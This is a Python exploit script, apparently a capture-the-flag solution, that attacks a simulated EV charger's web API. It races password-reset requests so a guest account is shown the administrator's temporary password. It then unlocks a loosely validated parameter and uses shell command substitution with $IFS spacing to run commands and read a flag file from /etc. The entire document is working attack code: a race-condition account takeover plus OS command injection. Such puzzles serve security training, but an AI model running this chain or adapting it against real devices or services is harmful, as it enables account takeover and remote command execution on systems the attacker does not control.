#!/usr/bin/env -S uv run --quiet --script
# /// script
# requires-python = ">=3.11"
# dependencies = ["requests>=2.32"]
# ///

from __future__ import annotations

import argparse
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

CTRL_RUNNING = re.compile(r"\[ctrl\] running (\S+) (.*)")
INVOKED_WITH = re.compile(r"invoked with \d+ arg\(s\): a(.*)")

CONDITIONAL = "read-only (conditional"


def step(number: int, text: str) -> None:
    print(f"\n[{number}] {text}", flush=True)


def info(text: str) -> None:
    print(f"    {text}", flush=True)


class Charger:
    def __init__(self, base: str) -> None:
        self.base = base.rstrip("/")
        self.http = requests.Session()
        self.http.verify = False
        self.token: str | None = None


    def _headers(self) -> dict[str, str]:
        return {"Authorization": f"Bearer {self.token}"} if self.token else {}

    def get(self, path: str, **kw) -> requests.Response:
        return self.http.get(
            f"{self.base}{path}",
            headers={**self._headers(), **kw.pop("headers", {})},
            timeout=kw.pop("timeout", 120),
            **kw,
        )

    def login(self, user: str, pwd: str) -> requests.Response:
        return self.http.post(
            f"{self.base}/api/login",
            json={"username": user, "password": pwd},
            timeout=30,
        )

    def read_param(self, pid: int) -> requests.Response:
        return self.get(f"/api/general/parameter/{pid}", timeout=30)

    def write_param(self, pid: int, value: str) -> tuple[int, str]:
        resp = self.http.put(
            f"{self.base}/api/general/parameter",
            json={"id": pid, "value": value},
            headers=self._headers(),
            timeout=60,
        )
        try:
            return resp.status_code, resp.json().get("error", "")
        except ValueError:
            return resp.status_code, resp.text[:80]

    def table(self) -> list[dict]:
        resp = self.get("/api/general/parameters", timeout=60)
        return resp.json() if resp.status_code == 200 else []


    def confirm_guest_is_blind(self) -> None:
        info(f"the parameter table this role can read has {len(self.table())} entries")
        resp = self.read_param(1)
        body = resp.json()
        info(f"reading any parameter: {resp.status_code} {body.get('error')}")
        needs = body.get("requires") or []
        info(f"the station says configuration needs one of: {needs}")
        code, error = self.write_param(1, "60")
        info(f"writing one: {code} {error}")

    def reset(self, username: str) -> requests.Response:
        return self.http.post(
            f"{self.base}/api/users/password-reset",
            json={"username": username},
            timeout=30,
        )

    def race_admin_password(self, rounds: int = 40, width: int = 16) -> str | None:
        found: list[str] = []
        stop = threading.Event()

        def client() -> requests.Session:
            http = requests.Session()
            http.verify = False
            return http

        def admin_reset() -> None:
            if not stop.is_set():
                client().post(
                    f"{self.base}/api/users/password-reset",
                    json={"username": "admin"}, timeout=30,
                )

        def guest_reset() -> None:
            if stop.is_set():
                return
            http = client()
            shown = http.post(
                f"{self.base}/api/users/password-reset",
                json={"username": "visitor"}, timeout=30,
            ).json().get("temporaryPassword", "")
            if not shown or stop.is_set():
                return
            resp = http.post(
                f"{self.base}/api/login",
                json={"username": "admin", "password": shown}, timeout=30,
            )
            if resp.status_code == 200:
                found.append(shown)
                stop.set()

        with ThreadPoolExecutor(max_workers=2 * width) as pool:
            for attempt in range(1, rounds + 1):
                jobs = []
                for _ in range(width):
                    jobs.append(pool.submit(guest_reset))
                    jobs.append(pool.submit(admin_reset))
                for job in jobs:
                    job.result()
                if found:
                    info(f"round {attempt}: the guest was shown the administrator's code")
                    return found[0]
        return None


    def find_loose_parameter(self, table: list[dict]) -> dict | None:
        candidates = [
            p for p in table if p["type"] == "string" and p["mutability"] == "ReadWrite"
        ]
        info(f"{len(candidates)} writable string parameters to try")
        interesting: list[dict] = []
        for param in candidates:
            code, error = self.write_param(param["id"], "eth0.2$(x)")
            if "argument not valid" in error:
                continue
            if CONDITIONAL in error:
                info(f"id {param['id']} ({param['name']}) is locked: {error}")
            elif code == 200:
                info(f"id {param['id']} ({param['name']}) took the value as it stands")
            else:
                continue
            interesting.append(param)
        info(f"{len(interesting)} of them did not call that value invalid")
        return interesting[0] if interesting else None

    @staticmethod
    def find_unlock(table: list[dict], locked: dict) -> dict | None:
        name = locked["name"]

        def shared(other: str) -> int:
            common = 0
            for a, b in zip(name, other, strict=False):
                if a != b:
                    break
                common += 1
            return common

        siblings = [
            p
            for p in table
            if p["id"] != locked["id"] and p["mutability"] == "ReadWrite"
        ]
        siblings.sort(key=lambda p: shared(p["name"]), reverse=True)
        for candidate in siblings[:4]:
            info(
                f"    neighbour by name: id {candidate['id']} {candidate['name']} "
                f"({shared(candidate['name'])} characters in common)"
            )
        return siblings[0] if siblings else None

    def next_value_for(self, param: dict) -> str:
        if param["type"] == "int":
            return str(int(param["value"] or 0) + 1)
        if param["type"] == "bool":
            return "0" if param["value"] == "1" else "1"
        return "1"


    def probe_filter(self, pid: int) -> set[str]:
        allowed: set[str] = set()
        for ch in ";|&`$(){}<>\\'\" \t":
            code, _error = self.write_param(pid, f"eth0.2{ch}")
            if code == 200:
                allowed.add(ch)
        return allowed

    @staticmethod
    def payload_for(command: str) -> str:
        out = []
        words = command.split(" ")
        for i, word in enumerate(words):
            if i:
                out.append("${IFS}" if re.match(r"[A-Za-z0-9_]", word) else "$IFS")
            out.append(word)
        return "a$(" + "".join(out) + ")"

    def run_helper(self, pid: int, command: str) -> str:
        payload = self.payload_for(command)
        code, error = self.write_param(pid, payload)
        if code != 200:
            raise SystemExit(f"payload rejected: {code} {error}")
        return self.get(
            "/logs/station.log", headers={"Range": "bytes=-16384"}
        ).text

    def words_from(self, output: str) -> list[str]:
        matches = list(INVOKED_WITH.finditer(output))
        if not matches:
            raise SystemExit(f"could not read the helper output:\n{output}")
        return matches[-1].group(1).split()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=18443)
    ap.add_argument("--user", default="visitor")
    ap.add_argument("--password", default="Sr7-Field.Access!24")
    args = ap.parse_args()

    started = time.monotonic()
    charger = Charger(f"https://{args.host}:{args.port}")

    serial = charger.get("/api/general/serial-number").json()["serialNumber"]
    print(f"target: {charger.base}  serial {serial}", flush=True)

    step(1, "the guest account can see nothing, so borrow the administrator's")
    resp = charger.login(args.user, args.password)
    if resp.status_code != 200:
        print(f"login failed: {resp.status_code} {resp.text}", file=sys.stderr)
        return 1
    charger.token = resp.json()["token"]
    info(f"signed in as {args.user}, role {resp.json()['role']}")
    charger.confirm_guest_is_blind()

    for name in ("visitor", "service", "admin"):
        resp = charger.reset(name)
        body = resp.json()
        shown = body.get("temporaryPassword")
        info(
            f"resetting {name}: {resp.status_code} "
            + (f"shown {shown}" if shown else body.get("sentTo") or body.get("error", ""))
        )

    temp = charger.race_admin_password()
    if temp is None:
        print("failed: the guest was never shown the administrator's code", file=sys.stderr)
        return 1
    resp = charger.login("admin", temp)
    charger.token = resp.json()["token"]
    info(f"signed in as admin with {temp}, role {resp.json()['role']}")

    step(2, "with configuration access, find the setting that is validated loosely")
    table = charger.table()
    info(f"{len(table)} parameters are readable now, with names")
    locked = charger.find_loose_parameter(table)
    if locked is None:
        print("failed: no string parameter behaved differently", file=sys.stderr)
        return 1
    inject_id = locked["id"]

    unlock = charger.find_unlock(table, locked)
    if unlock is None:
        print("failed: no candidate for the parameter the lock depends on", file=sys.stderr)
        return 1
    code, error = charger.write_param(unlock["id"], charger.next_value_for(unlock))
    info(f"moving id {unlock['id']} ({unlock['name']}) off its default: {code} {error}")

    code, error = charger.write_param(inject_id, "eth0.2")
    if error != "NO ERROR":
        print(f"failed: id {inject_id} is still locked: {error}", file=sys.stderr)
        return 1
    info(f"id {inject_id} is writable now")

    ctrl = [
        line
        for line in charger.get("/logs/station.log", headers={"Range": "bytes=-4096"}).text.splitlines()
        if "[ctrl] running" in line
    ]
    match = CTRL_RUNNING.search(ctrl[-1]) if ctrl else None
    if not match:
        print("failed: no helper script ran", file=sys.stderr)
        return 1
    info(f"writing it made the system agent run {match.group(1)}")

    step(3, "the value reaches that script unquoted")
    allowed = charger.probe_filter(inject_id)
    info("accepted metacharacters: " + " ".join(sorted(allowed)))
    if not {"$", "(", ")"} <= allowed:
        print("failed: command substitution is filtered", file=sys.stderr)
        return 1
    limit = next(p for p in charger.table() if p["id"] == inject_id).get("maxLength", 0)
    info(f"the parameter takes at most {limit} characters")

    def run(command: str) -> list[str]:
        payload = charger.payload_for(command)
        if len(payload) > limit:
            raise SystemExit(f"payload too long ({len(payload)}): {payload}")
        info(f"{payload}")
        return charger.words_from(charger.run_helper(inject_id, command))

    whoami = run("id")
    info(f"the script runs as {' '.join(whoami)}")
    if "uid=0(root)" in " ".join(whoami):
        print("failed: the helper is running as root", file=sys.stderr)
        return 1

    etc = run("ls /etc")
    config_dirs = [name for name in etc if "station" in name]
    if not config_dirs:
        print(f"failed: nothing station-shaped in /etc: {etc}", file=sys.stderr)
        return 1
    config = config_dirs[0]
    prefix = next(
        config[:n] for n in range(1, len(config) + 1)
        if [e for e in etc if e.startswith(config[:n])] == [config]
    )
    entries = run(f"ls /etc/{prefix}*")
    info(f"/etc/{config} contains: {' '.join(entries)}")
    interesting = [n for n in entries if "flag" in n or "commission" in n]
    if not interesting:
        print(f"failed: nothing flag-shaped in /etc/{config}", file=sys.stderr)
        return 1
    name = interesting[0]

    spellings = [
        f"/etc/{config}/{name}",
        f"/etc/{prefix}*/{name}",
        f"/*/*/{name}",
        f"*/*/{name}",
    ]
    target = None
    for spelling in spellings:
        if len(charger.payload_for(f"cat {spelling}")) > limit:
            continue
        if run(f"ls {spelling}") in ([f"/etc/{config}/{name}"], [f"etc/{config}/{name}"]):
            target = spelling
            break
    if target is None:
        print("failed: no spelling of the path fits the length limit", file=sys.stderr)
        return 1
    info(f"{target} names /etc/{config}/{name} and nothing else")
    out = charger.run_helper(inject_id, f"cat {target}")
    match = re.search(r"WPCTF\{[^}]*\}", out)
    if not match:
        print(f"failed: no flag in script output:\n{out}", file=sys.stderr)
        return 1

    print(f"\nflag: {match.group(0)}")
    print(f"solved in {time.monotonic() - started:.0f}s")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
